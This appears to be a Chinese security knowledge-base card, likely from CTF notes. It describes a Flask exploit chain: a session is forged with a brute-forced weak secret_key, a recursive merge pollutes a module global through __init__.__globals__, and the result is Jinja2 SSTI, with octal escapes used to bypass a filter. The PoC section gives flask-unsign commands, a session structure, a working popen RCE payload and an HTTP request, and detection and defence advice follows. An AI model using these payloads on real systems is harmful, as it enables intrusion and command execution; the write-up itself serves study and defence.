---
id: web-python-flask-merge-session-globals-template-string-ssti
title: 递归 merge 把伪造 session 并入对象：经 __init__.__globals__ 改写模块全局，再拼接进 render_template_string 触发 SSTI
type: scenario
domain: web
path: web/python
technique: merge-session-globals-template-string-ssti
tags:
- python
- flask
- class-pollution
- merge
- session
- jinja2
- ssti
- globals
- octal
- waf-bypass
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1182
  verified_at: '2026-12-13T19:17:27+08:00'
  notes: 已对照原文与全部 17 张图片核对：merge(session,admin) 递归合并、__init__.__globals__ 改模块全局 inventory、render_template_string 拼接 sink、re.sub 删字母下划线后用八进制转义绕过（img08-11 爆破 a123456、session 解码、污染后回显 flag）均一致。子类索引 132、每 worker 进程边界表述正确；未设 affected_versions（通用应用缺陷）。
url: /docs/web/python/web-python-flask-merge-session-globals-template-string-ssti/
draft: false
kb_aliases:
- session 递归 merge 污染
- merge session __init__ __globals__
- 模块全局变量改写为 SSTI payload
- render_template_string 拼接全局变量
- 八进制转义绕字母下划线过滤
---

## 一句话结论

应用把整个 session 字典递归 merge 进对象且不拦双下划线键时，攻击者用弱 secret_key 伪造带 `__init__.__globals__` 嵌套字典的 session，访问触发 merge 的路由即可把模块全局变量改写成 SSTI 模板串；随后在被 `render_template_string` 拼接渲染的接口读取该全局，字母/下划线过滤器用八进制转义绕过，最终模板求值执行命令。

## 原理

- **脆弱 merge**：`for k, v in src.items(): if hasattr(dst, '__getitem__'): ... elif hasattr(dst, k) and type(v) == dict: merge(v, getattr(dst, k)) else: setattr(dst, k, v)`。对 `__init__`、`__globals__` 等双下划线键 `hasattr` 恒为真，value 为 dict 时递归深入。
- **污染路径**：入口 `admin = Admin(); merge(session, admin)`，src 是攻击者可控的 session 字典。`__init__` 命中实例的绑定方法，递归进入；`__globals__` 是函数定义模块的全局命名空间 dict，再递归进入；最后把模块级全局 `inventory`（原本是 int 500）写成字符串。因为 `__globals__` 是 dict，合并函数从对象属性分支无缝切回 dict 分支执行 `dst[k] = v`。
- **session 作为污染源的特殊性**：Flask 客户端 session 只签名不加密，弱/已知 secret_key 下可用 flask-unsign 写入任意嵌套 JSON 值。污染数据不走请求体 JSON/表单，只校验请求体的过滤器会失效；且 session 可跨请求部分构造。
- **sink：全局变量被拼进模板源码**：`/admin/view_inventory` 取全局 `inventory`，经 `re.sub(r'[a-zA-Z_]', '', str(value))` 删除所有字母和下划线后，`render_template_string("商店库存:" + inventory_value + "已售出" + sold_value)` 把结果作为模板源码渲染——SSTI 成立，且污染入口与求值点在两个接口。
- **八进制转义绕过过滤器**：过滤器只删 ASCII 字母与下划线，保留反斜杠与数字；Jinja 求值阶段会把 `'\137'` 解码为 `_`。把整条链写成 `''['\137\137\143\154\141\163\163\137\137']...` 即可通过过滤并在模板层还原出 `__class__`、`__mro__`、`__subclasses__`、`__init__`、`__globals__`、`popen`、`read` 与命令串。
- **子类索引**：示例用 `''.__class__.__mro__[1].__subclasses__()[132].__init__.__globals__['popen']`（`os._wrap_close` 的 globals 中有 `popen`）；索引随环境/版本变化，需先在同版本环境用未转义 payload 定位。
- **进程边界**：污染写入的是当前 worker 的模块全局，跨请求有效但只在同一进程；多 worker 部署时污染与触发需落在同一进程（会话粘滞或单 worker）。

## 触发条件

- Flask 应用存在 `merge(user_controlled_dict, obj)` 递归合并，且不拒绝 `__` 开头/结尾的键。
- 攻击者能控制 merge 的 src：本场景为签名 session，需要弱/已知 secret_key（或其他能写入 session 的漏洞）；若应用另有 JSON/表单 merge 入口，session 弱密钥不是必需。
- 模块全局中存在会被拼接进 `render_template_string`/模板源码的变量，且对该变量只有弱过滤（如删字母/下划线）。
- 存在 Jinja2 SSTI 可用链（未启用沙箱），且命令回显/外带通道可用。

## 利用步骤

1. 读源码确认 `merge(session, obj)` 的调用点、可触达的 `__globals__` 键名与 sink 接口的拼接方式、过滤器字符集。
2. `flask-unsign --unsign --cookie '<session>' --wordlist <dict>` 爆破弱 secret_key。
3. 用 `flask-unsign --sign` 构造含污染结构的 session：`{'identity':'admin','username':'<任意>','__init__':{'__globals__':{'inventory':'{{</*八进制转义链*/>}}'}}}`。
4. 携带该 cookie 访问触发 merge 的路由（如 `/admin`），完成模块全局变量改写；污染为进程级、跨请求生效。
5. 访问读取该全局并渲染的接口（如 `/admin/view_inventory`），`render_template_string` 求值，命令输出直接回显在页面。
6. 若 `__subclasses__()` 索引未知，先在本地同版本环境枚举持 `popen` 的类索引，再生成八进制 payload。

## PoC

伪造并污染（示例 secret_key 已弱口令爆破得到）：

```bash
flask-unsign --sign --secret 'a123456' \
  --cookie "{'identity':'admin','username':'admin','__init__':{'__globals__':{'inventory':'{{PAYLOAD}}'}}}"
```

等价的 session 结构：

```python
{
  "identity": "admin",
  "username": "admin",
  "__init__": {"__globals__": {"inventory": "{{''['\\137\\137\\143\\154\\141\\163\\163\\137\\137']...}}"}}
}
```

解码后的 Jinja 链（示例索引 132）：

```jinja
{{''.__class__.__mro__[1].__subclasses__()[132].__init__.__globals__['popen']('cat /f*')['read']()}}
```

实际投递时整串改为八进制转义（`__class__` → `'\137\137\143\154\141\163\163\137\137'`，命令与 `popen`/`read` 同样转义），以通过 `re.sub(r'[a-zA-Z_]', '', ...)` 并保留模板语法符号。

```http
GET /admin/view_inventory HTTP/1.1
Cookie: session=<伪造的污染 session>
```

响应中该全局变量位置回显命令输出。

## 变体与关联

- **入口原子卡**：[[web-python-recursive-merge-class-pollution-globals-rce]]（merge→`__init__.__globals__` 的原理与类属性/secret_key/白名单 sink；本卡新增“session 作 src + 模块全局被拼进模板源码”的 sink）。
- **同入口变体**：[[web-python-flask-merge-pollution-jinja-delimiter-secret-key]]（merge 改 `app.jinja_env` 定界符与 secret_key）。
- **转义原子卡**：[[web-python-ssti-jinja2-letter-blacklist-octal-escape-subscript]]（字母被禁时的八进制下标 payload，本卡直接复用）。
- **变体**：被污染的全局可换成任何进入模板源码/格式化串/命令拼接的模块级变量；过滤器若连反斜杠或数字一起拦则八进制失效，需换 `request.args`/session 分段或 `|attr` 等方案；无弱 secret_key 时可从请求体 JSON/表单/反序列化寻找其它 merge src。
- **边界**：每 worker 独立进程；实例属性遮蔽、不可变对象、`__slots__` 会阻碍 merge；Jinja 沙箱禁用 `__subclasses__`/`__globals__` 时链不成立。

## 检测与防御

- 禁止把用户可控 dict（含 session 内容）递归 merge 进对象；对键做白名单并拒绝所有 `__` 键。
- `secret_key` 强随机并由密钥管理注入；不要把客户端 session 当可信数据源；改用服务端 session。
- 不要用模块全局可变变量作为模板源；过滤不能只删字母/下划线，必须在模板求值前拒绝 `{{`/`{%` 等语法或改用 `SandboxedEnvironment`。
- 检测：解码 session cookie 出现 `__init__`/`__globals__`/`inventory` 等异常键；merge 入口出现嵌套 dunder 键请求；模板渲染输入中出现八进制转义串与 `['...']` 下标组合；同一会话先访问 merge 路由再访问渲染路由的行为序列。
